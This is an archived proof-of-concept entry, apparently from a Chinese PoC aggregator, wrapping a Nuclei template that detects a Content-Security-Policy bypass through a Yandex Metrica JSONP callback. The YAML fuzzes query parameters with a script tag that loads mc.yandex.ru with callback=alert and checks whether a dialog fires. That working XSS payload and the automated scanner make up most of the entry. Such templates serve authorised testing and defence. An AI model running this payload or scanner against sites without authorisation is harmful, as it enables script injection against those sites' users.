---
title: 'yandex-mc-csp-bypass: Content-Security-Policy Bypass - Yandex MC'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Yandex Mc
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandex-mc-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/S7_N-XAqi8C7PnXHrIlGLwMClQN8V2nu5DPlZHjtUFx3GdNYOpt-6RhbVuUZ09dsHdG3t8VeP_mqzET47AZXTaK2nrfNcIt9dDi_x2vx57qVqQ
references:
- https://cve.imfht.com/poc_detail/2efac09b9537fe91bdeb015eaf3cc02407d1e104
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://yandex.com/support/metrica/en/code/install-counter-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.deteact.com/csp-bypass/
---

# yandex-mc-csp-bypass: Content-Security-Policy Bypass - Yandex MC

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S7_N-XAqi8C7PnXHrIlGLwMClQN8V2nu5DPlZHjtUFx3GdNYOpt-6RhbVuUZ09dsHdG3t8VeP_mqzET47AZXTaK2nrfNcIt9dDi_x2vx57qVqQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Yandex Mc
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yandex-mc-csp-bypass

info:
  name: Content-Security-Policy Bypass - Yandex MC
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yandex-mc,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "yandex.ru"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yandex_mc_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://mc.yandex.ru/watch/9528925/1?wmode=5&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yandex_mc_csp_xss == true"
# digest: 490a0046304402204f922bc1af31dad462cedfc3ffb70c67c8d4604615f9755b1a05ef90b32d3fc4022063c5eb37b11bab0dd479cc3a4ae2742065072c3ef1970a5fdbb60ce3270bb88e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yandex-mc-csp-bypass-content-security-policy-bypass-yandex-mc.yaml`](../../pocs/2025/2025_yandex-mc-csp-bypass-content-security-policy-bypass-yandex-mc.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandex-mc-csp-bypass.yaml
- https://cve.imfht.com/poc_detail/2efac09b9537fe91bdeb015eaf3cc02407d1e104
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://yandex.com/support/metrica/en/code/install-counter-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.deteact.com/csp-bypass/
